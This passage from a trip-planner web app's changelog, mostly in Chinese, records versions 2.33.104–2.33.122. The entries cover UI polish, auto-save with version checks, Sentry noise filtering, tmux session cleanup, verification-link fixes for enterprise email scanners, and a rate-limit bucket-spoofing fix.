- `/review` APPROVE（reviewer N1-N7 全修：install.sh exit code 註解 / jq macOS 內建提示 / drift test 指令 / shebang 一致 / log rotation 文件 / 5s heal re-verify / TODOS 搬 Completed）
- `/cso --diff` SAFE TO MERGE + M1 kill-switch + M2 state-transition 已併入同 PR；shell injection / secrets handling / Telegram URL injection 全 fuzz pass
- 實機 smoke test：guard.sh 在 prod box 偵測到第 4 次 drift + 自動 heal + Telegram alert
- syntax: zsh -n + plutil -lint 全綠

## [2.33.122] - 2026-05-26

**Feat — AccountPage 加編輯 display_name modal + 新 PATCH /api/account/profile endpoint**

User QA 提問「rayschiu 顯示 email」後 follow-up：v2.33.121 已對齊 sidebar/AccountPage fallback chain，本版補 user 主動設定 display_name 的 UI（之前只能透過 signup 「名稱（選填）」一次決定）。

### Added

- `functions/api/account/profile.ts`：新 `PATCH /api/account/profile` endpoint
  - Body `{ displayName?: string | null }`
  - Validation: trim、max 50 chars、empty string 視同 null（clear name）
  - `UPDATE users SET display_name + updated_at` + audit log (`table_name='user', action='update'`)
  - Response mirror `/api/oauth/userinfo` shape (camelCase)
- `src/pages/AccountPage.tsx`：hero name 旁加 ✏ pencil edit button → 點開 modal
  - Modal 含 input (auto-focus, maxLength 50) + 取消/儲存 button + ESC/Enter 鍵盤 a11y
  - 儲存成功 → `reloadUser()` + close + toast「名稱已更新」
  - Placeholder 顯 email local-part 暗示 fallback 行為

### Tests

- `tests/unit/account-display-name-edit.test.tsx` 12 條 regression：testid / state hooks / PATCH wire / trim / a11y / backend handler 結構

## [2.33.121] - 2026-05-26

**Fix — sidebar 顯整 email 而非 local-part，與 /account hero 不一致**

QA prod (rayschiu@fetci.com 帳號 `display_name=null`)：sidebar 左下顯「rayschiu@f...」(整 email 截字)，但 `/account` hero 顯「rayschiu」(local-part)。

Root cause：`DesktopSidebarConnected.tsx:29` 用 2-層 fallback `displayName ?? email`，但 `AccountPage.tsx:215` + `ChatPage.tsx:881` 用 canonical 3-層 `displayName || email.split('@')[0] || email`。Sidebar 後來沒同步。

### Changed

- `src/components/shell/DesktopSidebarConnected.tsx:29` 對齊 canonical 3-層 fallback chain
- `displayName ?? email.split('@')[0] ?? email` — null displayName 時用 email `@` 前段，與其他 4 處顯示位置一致

### Tests

- 新 `tests/unit/sidebar-name-fallback.test.ts` 6 條 regression（grep + sample-based 4 cases）
- 既有 `desktop-sidebar-connected.test.tsx`「falls back to email as name」test 對齊 — `'me@exampl'` (整 email truncated) → `'me'` (local-part) + 反向 assertion 鎖整 email 不再出現

## [2.33.120] - 2026-05-26

**Polish — NewTripPage 重複 CTA + TripDatePicker placeholder 高度落差 + 關 P3 TODO**

QA prod 截圖 3 個 follow-up：

### Changed

- `src/pages/NewTripPage.tsx`：拔 titlebar 右上「建立行程」`TitleBarPrimaryAction` button — 與下方 sticky bottom bar 已有的「建立行程」重複（兩個一模一樣的 CTA 視覺干擾）。Bottom bar 為 form context 內主 CTA，視覺平衡更穩。順手刪 `TitleBarPrimaryAction` import + 中間 `titleBarActions` 變數 + `actions={...}` prop。
- `src/components/TripDatePicker.styles.ts`：`.tp-date-value.is-placeholder` `font-size: 16px` → `22px` 對齊 value 字體。原本「出發」(有值 22px 字) 比「回程」(placeholder 16px 字) 約高 4-6px → trigger button 視覺不對齊。Placeholder 仍是 muted color + weight 500 維持「未填寫」hint，但 box 高度一致。

### Removed

- `TODOS.md` Active section 拔「AI 健檢歷史資料丟失（v2.31.0 ~ v2.33.85，3 週窗口）」P3 entry — v2.33.85 已根治 root cause（auth.email → auth.userId），user 2026-05-25 confirmed 不救也不重跑既存 8 筆 `[AI 健檢]` request reply (raw findings_json 無)。Active 剩 P1 Funnel-guard launchd 護衛 1 項。

### Updated tests

- `tests/e2e/qa-flows.spec.js`: `new-trip-titlebar-create` testid → `new-trip-submit`（bottom bar button）
- `tests/unit/new-trip-page-smoke.test.tsx`: TitleBarPrimaryAction assertion 反轉 — 鎖 `not.toMatch(/TitleBarPrimaryAction/)` + 鎖 `new-trip-submit` testid 存在

## [2.33.119] - 2026-05-26

**Polish — 拔 AI 健檢 titlebar 數字 badge（孤兒 + 重複）**

v2.33.118 加的 titlebar refresh-cw icon 旁的 findings 數字 badge：在頁面內無價值（meta「共 N 項建議」+ 下方 findings list 已重複此資訊），跨頁入口（TripCardMenu / trip card）目前都沒帶 badge，所以這顆是孤兒。

### Changed

- `src/pages/TripHealthCheckPage.tsx`：拔掉 titlebar `.tp-ai-health-titlebar-badge` JSX block (4 lines) + CSS rule (16 lines)
- titlebar button 純粹是「重新生成」action，與 findings count 解耦
- Regression test 反轉 assertion — 鎖 badge 不再存在（防後續誤加）

## [2.33.118] - 2026-05-26

**Fix — AI 健檢 page CTA 風格不一致 + 意義不明 (dark mode QA 復現)**

prod QA mobile dark mode 截圖顯示：titlebar 右上的 sparkle icon-only button (`TitleBarPrimaryAction is-primary`) 在 dark mode 下 brown accent fill 與 chrome 不協調，icon 沒 label 看不出按下會做什麼（pending state 還 disabled brown box 仍佔位）。

### Redesign — state-based CTA

| State | CTA 位置 | 樣式 |
|---|---|---|
| empty (entryCount=0) | titlebar **無 action** | 上方 banner 提示「先加入景點再執行健檢」|
| idle (entry > 0 + 未做過) | **body 中央 pill button**「開始 AI 健檢」 | accent-filled pill (主 CTA) |
| pending | titlebar ghost icon button | refresh-cw + spin animation, disabled |
| completed | titlebar ghost icon button | refresh-cw + 數字 badge (findings 數量) |
| failed | titlebar ghost icon button | refresh-cw 重試 |

### Why ghost + refresh-cw

- **Ghost**（`.tp-titlebar-action` 無 `.is-primary`）= 與其他 form page titlebar functional icon 同 family，不在 dark mode 突兀
- **refresh-cw**（lucide dual-arrow cycle）= 「重新生成」語意明確（取代 sparkle 的「魔法／裝飾」感）
- **Spin animation** when pending = 動態 affordance 表「正在進行」（`prefers-reduced-motion` 關掉動畫保 a11y）
- **數字 badge** = completed 時直接顯 findings 數量，user 不需打開頁面就知 N 個建議

### Changed

- `src/pages/TripHealthCheckPage.tsx` 拔 `TitleBarPrimaryAction` import；titlebar action 改 conditional render（只 report 存在時顯）；empty card 加 body CTA
- `src/components/shared/Icon.tsx` 加 lucide `refresh-cw` icon (dual-arrow cycle)

### Added

- `tests/unit/trip-health-check-cta-redesign.test.ts` regression 9 條：icon registry / titlebar conditional / ghost style / refresh-cw / spin / badge / body CTA / pill style / reduced-motion
- 既有 `trip-health-check-empty-guard.test.ts` `button disabled 條件` assertion 對齊新設計（CTA 拆 2 個 button，entryCount === 0 guard 搬到 body CTA）

## [2.33.117] - 2026-05-26

**Fix — 未登入 page 不認 user dark mode 設定 / 系統 prefers-color-scheme（FOUC）**

QA 復現：user 在 app 內切過 dark 後登出，再進 `/login` / `/signup` / `/login/forgot` / `/auth/verify-email` / `/auth/password/reset` 任一 pre-login page，**第一個 paint 是 light**，再切 dark（FOUC, Flash of Unstyled Content）。視覺感受像「未登入頁不認 dark 設定」。

Root cause：`<DarkModeInit />` 雖然 mount 在 `<Routes>` 外（v2.31.25 fix），但 `useDarkMode` 用 `useEffect` 加 `body.dark` class — 必須等 React mount + 第一輪 commit phase 才會 fire，第一個 paint 用的是 body 預設（light）。

### Added

- `index.html` `<body>` 開頭加 **inline blocking script**：sync 讀 `tp-color-mode` localStorage + 檢查 `prefers-color-scheme` + 加 `body.dark` class + 更新 `<meta name="theme-color">`。在 React mount **之前**完成，第一個 paint 就是正確主題。
- Script mirror `src/lib/localStorage.ts` LsEntry shape (`{v, exp}` + TTL 檢查) 和 `useDarkMode.readColorMode` logic（含 legacy `tp-dark` boolean key fallback）
- `tests/unit/index-html-fouc-dark.test.ts` regression 7 條：grep 鎖 script 內容 + 在 reactRoot 之前 + VerifyEmailPage token 對齊

### Changed

- `src/pages/VerifyEmailPage.tsx`：`var(--color-bg)` → `var(--color-secondary)`、`var(--color-paper)` → `var(--color-background)`。前兩個 token 從未定義（fallback `transparent` 偶然看起來 dark mode "正常"，但實際是 body bg 穿透，無 contrast）。對齊其他 auth page (Forgot / Reset / Signup) 標準 token 慣例。

## [2.33.116] - 2026-05-26

**Fix — `/auth/password/reset` success / error state 的 `<a class="tp-btn">` 沒置中**

QA prod 復現（user 完成密碼重設後）：「密碼已更新」success page 上「前往登入」button 靠左、不對齊上方置中的標題與 icon。Error state「這個連結無法使用了」+「重新申請重設密碼」button 同 pattern。

Root cause：`.tp-auth-card` 沒設 text-align，內層 `<a>` 是 inline-block → 預設靠左。其他元素（brand / icon / headline）都各自有 centering style；只有 standalone button 沒包 centering wrapper。

### Changed

- `src/pages/ResetPasswordPage.tsx` SCOPED_STYLES 加 1 條 CSS rule：
  `.tp-auth-card > .tp-btn-primary { display: block; width: fit-content; margin: 0 auto; }`
- 只命中 result/success state 的 standalone button（form 內的 submit button 在 `<form>` 內，不受此 selector 影響 — 不破壞登入 / 註冊 form 既有 layout）

## [2.33.115] - 2026-05-26

**Fix — `/map` 頁空 trips 時右側面板半屏空白，左右兩邊都顯重複的「先建立行程」hint**

QA prod 復現：新 user 登入後若無任何 trip，`/map` 顯示左側「還沒有行程可以看」card + `+ 新增行程` button，**同時**右側 sheet 仍渲染顯示「左側建立第一個行程後，地圖會用真實導航路線把每個景點串起來」hint。兩邊訊息語意重複且右側佔半屏空白 → 視覺很怪、UX 像 broken。

### Changed

- `src/pages/GlobalMapPage.tsx`：AppShell `sheet={sheet}` → `sheet={hasNoTrips ? undefined : sheet}`
- AppShell 收到 undefined sheet 自動降 2-pane layout（per AppShell.tsx:188 `(sheet || sheetPortalId) ? 3PANE : 2PANE`）
- 空 trips 改顯 1-col layout（sidebar + main only），左側 empty-state card 居中顯示

### Added

- `tests/unit/global-map-empty-hide-sheet.test.ts` regression：grep 鎖 `sheet={hasNoTrips ? undefined : sheet}` pattern

## [2.33.114] - 2026-05-26

**Fix — Email verification token 被企業 email scanner pre-consume，user 點信件連結看到「已使用」**

QA 復現（2026-05-25, rayschiu@fetci.com signup）：

- 23:37:45 signup → 寄 verification 信
- 23:38:02 (+17s) `email_verified_at` 自動寫入 timestamp — **user 還沒收到信**
- User 點信件連結 → `VerifyEmailPage` 顯「此驗證連結已經使用過了」誤導訊息

Root cause：v2.33.59 `VerifyEmailPage.tsx` `useEffect(() => performVerify(), [token])` mount 時 auto-POST `/api/oauth/verify`。設計假設是「Email client image-preview 不會跑 JS」，但 enterprise email security 服務（**Mimecast / Microsoft Safe Links / Proofpoint URL Sandbox**）跑 headless Chromium 做 deep link inspection：載入頁面 → JS 執行 → useEffect 觸發 → silent consume token。所有企業 user 都中。

帳號其實已 verified（scanner 那次完成的），但 UX 像 broken — 永遠收不到「成功」的反饋。

### Changed

- `src/pages/VerifyEmailPage.tsx` 拔掉 `useEffect` auto-POST。Mount 時若有 token → `status='idle'` 顯示「點此完成驗證」button；user 點擊才 POST `/api/oauth/verify` consume token。Scanner headless render 不會自動 click button → token 不被 pre-consume。
- 拔 `useEffect` import（只剩 `useState`）；`missing_token` error 改在 `useState` initializer derive，不再 render 時 setState。

### Added

- `tests/unit/round-13-server-residuals.test.ts` regression：grep 鎖 `useEffect(...performVerify)` 不存在 + `verify-email-confirm-btn` testid + import 簽名
- `tests/unit/untested-pages-smoke.test.tsx` 加 `verify-email-status-idle` + `verify-email-confirm-btn` 預期 assertion

### Defense rationale

User gesture (click button) 不能被 headless scanner 觸發 — 它們不會「假裝 user」點 UI element（會被 reCAPTCHA / behavior detection 偵測到）。是該類 token 消費點的標準防護。

## [2.33.113] - 2026-05-26

**Fix — CF Worker `/trigger` fetch 3s AbortController timeout 太緊 → Telegram 噪音 alert**

Prod 觀察（request 210, 2026-05-25 15:57 UTC）：user POST `/api/requests` → CF Worker `fetch(TRIPLINE_API_URL + '/trigger')` 在 3s 內收 abort → Telegram alert「即時觸發失敗 (The operation was aborted)」。但 mac mini api-server log 顯示 /trigger HTTP 是有收到的（INSERT 15:57:10 → mac mini 收 15:57:14.978 = **4.978s**），只是早超過 CF AbortController 的 3s 上限。Request 仍由 10min cron 兜底處理完成，functional 沒壞，但 user 收 noise alert + 體感 lag。

Root cause：CF Edge → Tailscale Funnel (`*.ts.net`) 的 cold connection 路徑——DNS 解析 + TCP connect 跨洲 + TLS handshake + 偶爾 DERP relay setup——首次或 idle 後可達 4-5s，3s timeout 必 abort。Hot path 連線正常 < 1s 沒事，所以 alert 是 intermittent noise。

### Changed
- `functions/api/requests.ts:187` AbortController timeout 3000 → 8000ms
- `functions/api/trips/[id]/health-check.ts:220` 同樣 3000 → 8000ms
- 8s 涵蓋 99% cold path；request 仍由 10min mac mini cron 兜底保證最終一致性

## [2.33.112] - 2026-05-26

**Fix — Sentry 過濾 Playwright / Lighthouse / localhost noise（防 prod issue queue 被 CI 噪音污染）**

Daily-check 2026-05-26 抓到 2 個 Sentry unresolved issue 都是 CI 環境噪音、userCount=0：

- `#7464853493` Error: 系統發生錯誤 — `localhost:3001/login` + HeadlessChrome 145，breadcrumbs 顯示 fetch `/api/trips/...` 502（local backend 沒在跑）→ apiClient.fromResponse 拋 ApiError → ErrorBoundary 報。
- `#7504308794` React error #310 (Rendered more hooks) — `localhost:3000/trip/.../edit` + HeadlessChrome 145，breadcrumbs 含 `Service Worker registration blocked by Playwright`，stack 落在 `datepicker` chunk 內 `useMemo` → react-day-picker 9.14 + React 19 在 production-mode 縮寫下的 internal hooks-count mismatch。

Root cause：兩者皆 Playwright / Lighthouse 在本機 preview build 跑出來的，從未影響真實 user。`src/lib/sentry.ts` `init` 完全沒 `beforeSend`，所有事件都進 prod queue。

### Added
- `src/lib/sentry.ts::isNoiseEvent(event)` — drop event when URL host 是 `localhost` / `127.0.0.1`，或 User-Agent / `contexts.browser.name` match `HeadlessChrome|Playwright|Lighthouse`
- Sentry `init` 套用 `beforeSend(event) => isNoiseEvent(event) ? null : event`
- 10 個 unit test：localhost:3000/3001/127.0.0.1 URL、HeadlessChrome/Playwright/Lighthouse UA、browser context name、真實 Chrome 不誤殺、defaults-to-ship、`docs#localhost` path 不誤殺

### Verified
- `npm run typecheck` 通過
- `npx vitest run` 全綠（327 files / 2698 tests）
- production user 用真實 Chrome + URL 是 `trip-planner-dby.pages.dev` → filter 不誤殺

### Follow-up
- react-day-picker 9.14 + React 19 hooks mismatch 真實 root cause 待真實 user 觸發後再 prioritize（目前 0 user impact）

## [2.33.111] - 2026-05-25

**Fix — orphan tmux session 永遠不被清，AI 健檢 cron 永真 skip**

Prod 觀察：今天下午 3:07 user 觸發 AI 健檢（trip_requests #209），CF Worker fetch funnel `/trigger` 收 530（funnel drift 第三次發生，另一個 issue 已修），cron 15min 兜底 retry 仍 530 → Telegram alert。即使 funnel 之後自然恢復，request 209 仍卡 1h21m 才完成。同期 request 208 也卡 3h08m。

Root cause：`scripts/tripline-api-server.ts:92` `SESSION_PREFIX = 'tripline-request-'`，但 v2.33.27 per-skill rename 後實際 session 命名是 `tripline-tp-request-*` / `tripline-tp-daily-check-*`。`cleanupOrphans` 用 `name.startsWith(SESSION_PREFIX)` filter 永遠 false → orphan 完全不被清。其後 cron 每 10 min fire 都因 `hasActiveSession()` 命中 → skip 新 spawn。AI 健檢 / tp-request request 永遠卡在 status='open'。

實證：今早 04:38 UTC 一個 `tripline-tp-request-1779683905609-1669` session 卡 9h26m+ 沒結束，cron 每 10 分鐘 fire 都 skip。

### Changed
- `cleanupOrphans` 改用「ALLOWED_SKILLS-derived prefix set + LEGACY」allowlist-driven 比對 — 自動跟著新 skill 走免雙重維護，也不誤殺 user 手動的 `tripline-debug` 等 ad-hoc session
- `tmux ls -F` format 改 `#{session_name}|#{session_created}` + `split('|')`（tmux 自 2017 起拒絕 `|` 在 session name），防 session name 含空格時 cleanupOrphans skip 但 hasActiveSession 仍 match 的同病灶 race（adversarial review 發現）
- `hasActiveSession(skillCommand)` 簽名改 required（原 optional 三元 fallback 從未 reach）
- `LEGACY_SESSION_PREFIX = 'tripline-request-'` 抽常數取代 hardcoded literal

### Removed
- 死碼 `SESSION_PREFIX` const + hasActiveSession 三元 fallback path
- stale comment 寫 `tripline-request-<timestamp>-<pid>` v2.33.27 後已不正確 → 更新 per-skill 命名

### Added
- `getKnownSessionPrefixes()` helper：從 ALLOWED_SKILLS derive 已知 prefix list
- `tests/unit/api-server-cleanup-orphans-prefix.test.ts` regression 9 條：source-grep + sample logic（含 negative case 防誤殺 `tripline-debug`）

## [2.33.110] - 2026-05-25

**Polish — AI 健檢頁拔 sticky bottom bar 改 title bar action**

QA prod 報告（沖繩七日遊行程表 mobile）：往上捲動時 GlobalBottomNav 5-tab nav 隱藏，但 AI 健檢 sticky bottom bar (`.tp-ai-health-bottombar`) 留在原位，下方留出 nav 高度空白，緊接下一張 finding card 從 bar 底下「冒出來」視覺奇怪。

修：拔掉 sticky bottom bar 整塊，把主 CTA「開始健檢／重新生成／再重新生成／健檢進行中⋯／送出中⋯」改用 `<TitleBarPrimaryAction icon="sparkle">` 放 TitleBar `actions` slot（icon-only + hover tooltip + label hidden via CSS 對齊既有 5 個 form page pattern）。「回行程」由 TitleBar 左上 `←` 取代（`backLabel="回行程"`），不再重複 button。

`entryCount === 0` empty trip guard 從 bottombar inline hint 改頁面 body 的 `.tp-ai-health-notice` banner（accent border-left + tertiary-bg），與 title bar action `disabled` 配合補語意。

也順便 update DESIGN.md (line 407) 把 「Sticky bottom bar」描述改 「Title bar action」。

**修改**：
- `src/pages/TripHealthCheckPage.tsx`：import TitleBarPrimaryAction、TitleBar 加 `actions`、移除整個 bottombar JSX block (line 811-843)、加 `.tp-ai-health-notice` banner、CSS 移除 64 行 `.tp-ai-health-bottombar` 規則、加 8 行 notice 規則
- `DESIGN.md`：line 407-409 描述更新

**測試**：`npx vitest run tests/unit/trip-health-check` 19/19 pass（`ai-health-start-btn` testid 保留在 TitleBarPrimaryAction，`ai-health-empty-hint` testid 保留在 notice banner，文字 `textContent` assertion 仍命中 hidden span label）

## [2.33.109] - 2026-05-25

**Fix — AI 健檢頁 dark mode bottombar 顏色**

QA prod 報告（沖繩七日遊行程表 mobile dark mode）：「開始健檢」button 所在 sticky bottom bar 是淺米色 `rgba(250, 244, 234, 0.86)`，dark mode 下整條 bar 跟頁面 `#1A140F` 深棕背景完全不和諧。

修：`src/pages/TripHealthCheckPage.tsx` `.tp-ai-health-bottombar` background 從寫死米色改 `color-mix(in srgb, var(--color-background) 86%, transparent)` 對齊既有 frosted-glass nav pattern。dark mode token 自動 follow，無需新 override。順便加 `-webkit-backdrop-filter` for Safari + 用 `var(--blur-glass)` token 取代寫死 14px。

**Note — AI 健檢報告資料 missing 不是 v2.33.108 regression**

同 QA report：「資料不見了」。D1 query 確認 `trip_health_reports` 表 0 rows。Root cause: migration 0069 (v2.33.60 round 14, 加 FK constraint) 用 `INSERT SELECT INNER JOIN users` swap 舊 row，但 v2.33.85 前 code bug 把 `auth.email` 寫進 `user_id` (應為 uuid)，那些 row 在 INNER JOIN 階段全 filter 掉 → 0 rows 留存。當前 GET endpoint 對空 table 回 `report: null` 正確；前端 empty state「尚未健檢過此行程」正確顯示。User 需要重新跑「開始健檢」(3-7 分鐘 Claude call) 生成新報告。

非 v2.33.108 introduced — 歷史 data loss event，無 backup 可 restore。

## [2.33.108] - 2026-05-25

**Round 57 — 編輯即儲存（auto-save）+ 移除「儲存」button + entries/segments OCC version**

完整 UX 轉換：edit pages 移除 explicit「儲存」button，改為 inline auto-save。

### Backend
- **Migration 0072**：`trip_entries.version` + `trip_segments.version` INTEGER OCC counter
- **PATCH /api/trips/:id/entries/:eid**：接 `expectedVersion` body field → 用 atomic SQL CAS（`WHERE id = ? AND version = ?`）+ `SET version = version + 1`；不符 → 409 `STALE_ENTRY`。omit `expectedVersion` → backward-compat skip check（但 version 仍 bump）
- **PATCH /api/trips/:id/segments/:sid**：同 OCC pattern（pre-SELECT check，multi-branch UPDATE 不適合 atomic CAS）。所有 UPDATE 分支加 `version = version + 1`
- **GET /api/trips/:id/segments**：response 加 `version` 欄位給 frontend OCC 用

### Frontend infra
- **`src/hooks/useAutosave.ts`** — debounce 800ms + onBlur flush + OCC retry-once + offline state（networkBus）+ saved 2s indicator
- **`src/components/shared/SaveStatus.tsx`** — pending/saving/saved/error/offline indicator pill 取代 explicit「儲存」button reassurance

### UI 變動（移除「儲存」button + auto-save wired）
- **TravelPillDialog (modal)**：mode option click → 立即 PATCH（非 transit）；transit min input → onBlur PATCH；移除「儲存」「取消」button，改「關閉」+ SaveStatus
- **TimelineRail note inline edit**：textarea onBlur / Cmd+Enter / ESC 都 flush + close；改「完成」button + SaveStatus
- **EditEntryPage**：useEffect 800ms debounce auto-save；TitleBar 儲存 button → SaveStatus；移除 ConfirmModal discard flow
- **EditTripPage**：同 pattern，PUT /trips full body；移除底部「儲存變更」button；「取消」改「返回」

### Test 更新
- `travel-pill-tap-switch.test.tsx`、`timeline-rail-inline-expand.test.tsx`、`edit-entry-page.test.tsx` 重寫對齊 auto-save flow

### 既有 patterns 保留
- ExplorePage heart toggle / CollabPanel role select / Drag-reorder optimistic（已是 immediate save baseline）
- Tier 2 creation pages「建立 / 完成」button 保留（commit semantic，非 save）
- Tier 3 destructive button（Delete / OAuth invite）保留 explicit confirm

### 測試
- TypeScript src/ + functions/: 0 error
- Unit tests: **325 files / 2675 tests** pass
- API tests: **73 files / 780 tests** pass

## [2.33.107] - 2026-05-25

**Round 56 — /tp-code-review 100% mode + actionable TODOs ship + Lighthouse blocking gate**

完整 code quality sweep（24 項 fix）+ actionable TODOs 上 prod + 移除不啟動 TODOs。

### Code review fixes (rounds 1-5)

**CR rules**
- **CR-6** 刪 dead `InfoBox.tsx` + `Shop.tsx` + `mapDay.ts` infoBoxes build + `timeline.ts` types；`safeText` helper 搬 `src/lib/safeText.ts`
- **CR-7** 新 `src/server/cryptoBuffer.ts` 抽 `toArrayBuffer` helper，`jwt.ts` 5→0、`hkdf.ts` 3→0 `as unknown as`
- **CR-10** `TripPage.tsx` 用 `isTripListItem` type guard 取代強制陣列轉型
- **AppError 統一**：`invitations.ts` / `oauth/login` / `oauth/signup` / `oauth/reset-password` 自建 `errorResponse` → `AppError` + 加 13 codes 進 `ErrorCode` enum；OAuth wire (`authorize.ts` / `revoke.ts` / `token.ts`) 自建 `jsonError` → `oauthErrorResponse`；inline 429 → `buildRateLimitResponse`；OAuth `consent.ts` / `forgot-password.ts` / `send-verification.ts` 同步處理
- `_id_token.ts` 2 處 `throw new Error` → `AppError('SYS_INTERNAL', detail)`

**React Best Practices**
- **RBP-21** `DaySkeleton.tsx` + `TpMap.tsx` inline styles hoist module-level const
- **RBP-26** `TripCardMenu.tsx` + `TripsListPage.tsx` scroll/resize 加 `{capture, passive}`
- **RBP-30** `poiHours.ts` 平日/週末 `.map().filter()` → `reduce` 一次過

**CSS HIG**
- **H2** 4 styles.ts + `AppShell.tsx` 寫死 0.15s/0.12s/200ms → `var(--transition-duration-fast/normal)`；PTR 80ms 保留 + H2 exception 註釋
- **H6** 10 處 accent surface 改 `var(--color-accent-foreground)`；overlay / sidebar 5 處加 H6 exception 註釋
- **H13** 14 處 button `min-height: 32px` + TripCardMenu 32×32 → `var(--spacing-tap-min)` (44px)
- **H16** 11 處寫死 border-radius (8/10/16/999/2/4px) → `var(--radius-md/lg/xl/full)`

**命名規範**
- `keyCache` → `KEY_CACHE`、`offlineSubscribers/onlineSubscribers` → `_SUBSCRIBERS`
- API `id` 命名加 documented design intent 註釋（POI/permission record id 不適用 tripId 規則）

**Misc**
- `ExplorePage` `/poi-search` raw fetch → `apiFetch`（含 abort signal）；test mock 改 `apiFetchMock`
- `oauth/login.ts` docstring 修 `Rate limit deferred V2-P6` → 實際已實作的 per-IP + per-email rate-limit
- AlertPanel icon 32×32 加 documented exception（non-interactive container）
- `cache.ts` async chain 加 documented exception（`bind(key)` depends on `buildKey`，無 parallel 機會）

### Actionable TODOs ship

- **safeColor bug fix**：`src/lib/constants.ts:19` fallback `var(--blue-light)` token 不存在 → 改 `var(--color-accent)`（v2.23.0 google-maps-migration 後 `--blue-light` 已不存在）
- **trip_invitations 30-day cleanup cron**：新 `.github/workflows/invitation-cleanup.yml` + `scripts/cleanup-invitations.sql`，daily 03:00 UTC DELETE 30 天前 expired/accepted invitations，兌現 `migration 0040` 註解承諾
- **Lighthouse blocking gate**：`lighthouserc.json` 5 assertion 由 `warn` → `error` 阻擋效能 regression。閾值 LCP 3000ms、TBT 400ms、CLS 0.15、performance 0.7、accessibility 0.9（後續觀察 baseline 再 tighten）

### Source TODOs upgraded to shipped features

- **#1 picker pre-fill (`AddCustomStopPage.tsx`)**：custom-stop picker `initialCenter` 改用 currentDay timeline 最後 entry 的 master stopPoi coord（`?all=1` endpoint 取 timeline + `stopPois[sortOrder=1]`）。空 timeline / 缺 coord → 退回 destinations fallback chain。
- **#2 `_session.ts` ctx.waitUntil thread**：`getSessionUser` / `requireSessionUser` 簽名加 optional `waitUntil` param，4 callers（`_middleware.ts` / `oauth/consent.ts` / `oauth/logout.ts` / `oauth/authorize.ts` 走 consent 路徑）pass `context.waitUntil.bind(context)`。session_devices `last_seen_at` UPDATE 不再依賴 microtask survival — Workers runtime 保證 fire-and-forget UPDATE 在 response return 後仍跑完。
- **#4 Google Cloud Monitoring API integration**：新 `functions/api/_gcp_monitoring.ts` — service-account JWT (RS256) auth → OAuth2 jwt-bearer grant → access_token cache (in-isolate, 50min refresh)；`monitoring.googleapis.com/v3/projects/:id/timeSeries` query `serviceruntime.googleapis.com/api/request_count` 依 `consumed_api` label 分組。`quota-estimate.ts` 先試 GCP（ground truth）失敗 / env 缺失 fallback D1 proxy。Required env: `GCP_SERVICE_ACCOUNT_KEY_JSON` + optional `GCP_PROJECT_ID`。Response 加 `source: 'gcp' | 'd1-proxy'` 欄位讓 caller 區分準度。

### 測試

- TypeScript src/ + functions/: 0 error
- Unit tests: **325 files / 2679 tests** pass
- API tests: **73 files / 780 tests** pass

## [2.33.106] - 2026-05-25

**Round 55 — /review batch 10: 收尾全部 deferred test gaps (T-1/T-3/T-4/T-6/T-7)**

非 code 行為變動，純補 deferred test gap：

1. **T-1 POI enrich integration test（新檔 `poi-enrich.integration.test.ts`）**：
   12 個 test 涵蓋 auth gate / id 驗證 / 非 admin tripId 必填 / 寫權限 / POI 不存在
   / 缺 place_id / API key 缺 / OPERATIONAL / CLOSED_PERMANENTLY / CLOSED_TEMPORARILY
   / Google 404 missing / owner with trip write permission。Google client 走
   vi.mock fixture。

2. **T-4 recompute-travel failure paths（既有檔擴充）**：5 個 negative test
   covering 無寫權限 403 / trip 不存在 / 空 trip 0 pairs / API key 缺 5xx /
   entry 缺 coords skip pair。

3. **T-7 alternates POST validation（既有檔擴充）**：9 個 body validation test
   涵蓋 string body / array body / entryPoisVersion 型別 / poiId 負數 / 0 /
   小數 / string / 不存在 ID 404 / empty body。

4. **T-3 use-route.test.ts setTimeout race fix**：2 個 test 把 `setTimeout(50)`
   race 改為 `waitFor` 等 fetch 被 call + result settle，避免 CI 慢機 race。

5. **T-6 oauth toBeTruthy → toBeDefined（lint）**：5 個 oauth test 檔 8 個
   mock-find 結果 assertion 改為更精確的 `.toBeDefined()`。Retry-After
   header / kid 等語意上 truthy 是正確的，不動。

Verified: 780/780 API integration pass + tsc clean。

## [2.33.105] - 2026-05-25

**Round 54 — /review batch 9: SEC-2 poi-favorites bucket-spoof DoS prevention（4-caller refactor）**

`pickFavoriteRateLimitBucket` 之前從 `body.companionRequestId` (claimed) 直接
組 bucket key 並在 actor resolve 之前 bump。Attack：unauthenticated attacker
送 X-Request-Scope: companion + companionRequestId: 999 → bucket
`poi-favorites-post:companion:999` 被 bump 即使後續 actor resolve 401。
10 個 fake request → bucket lock 60s → 之後 legit user with requestId=999
被擋 429。

Fix（4-caller refactor）：
- 新 `preGateFavoriteThrottle(env, request)` — pre-gate per-IP throttle
  (200/5min/IP)，在 actor resolve / DB work 之前擋 unauthenticated hammering。
- 新 `pickFavoriteBucketForActor(actor, prefix, isAdminBypass)` — bucket key
  用 RESOLVED actor 而非 claimed body。Admin V2 user bypass 由 caller 控制
  （保留既有語意）。
- 移除舊 `pickFavoriteRateLimitBucket` 完全 rip-out。
- 4 callers 改流程：pre-gate IP throttle → parse body → validation early reject
  → resolve actor → pick post-gate bucket → bump → proceed。
- 新 `RATE_LIMITS.POI_FAVORITES_PRE_GATE_IP` preset (200/5min/IP, 5min lockout)。

涵蓋 endpoints：
- `GET /api/poi-favorites`（companion path 新增 pre-gate）
- `POST /api/poi-favorites`
- `DELETE /api/poi-favorites/:id`（新增 pre-gate）
- `POST /api/poi-favorites/:id/add-to-trip`

更新 1 個 burst-concurrent test 對齊 post-gate bucket order；新增 4 個 SEC-2
regression test（spoof, lock prevention, pre-gate enforcement, resolved-actor
bucket）。

Verified: 754/754 API integration pass + tsc clean。

## [2.33.104] - 2026-05-25

**Round 53 — /review batch 8: test coverage gaps 補上 18 個 test (T-5/T-8/T-9/T-10)**

非 code 行為變動，補 test gap：

1. **T-5 PATCH /api/requests/:id status 推進 monotonicity**：5 個 test 覆蓋
   open→completed 允許 / completed→open 拒絕 / completed→processing 拒絕 /
   completed→failed 允許（任何狀態都可標記 failed）/ 未知 value 拒絕。
2. **T-8 POST /api/places/autocomplete（新 test 檔）**：9 個 test 覆蓋 auth
   gate / q 長度驗證 / sessionToken 驗證 / regionCode 驗證 / API key 缺失
   502 / happy path / rate-limit 429 + Retry-After。
3. **T-9 GET /api/trips/:id/health-check findings camelCase round-trip**：
   驗 action_target → actionTarget、entry_id → entryId 經 deepCamel 轉換。
4. **T-9 CR-8 attack vector regression**：chat 偽裝 `[AI 健檢]` prefix 但無
   linkage row → hook 不觸發、trip_health_reports 不被誤寫。
5. **T-10 entries-batch sort_order UNIQUE invariant**：同 day_id 重複 →
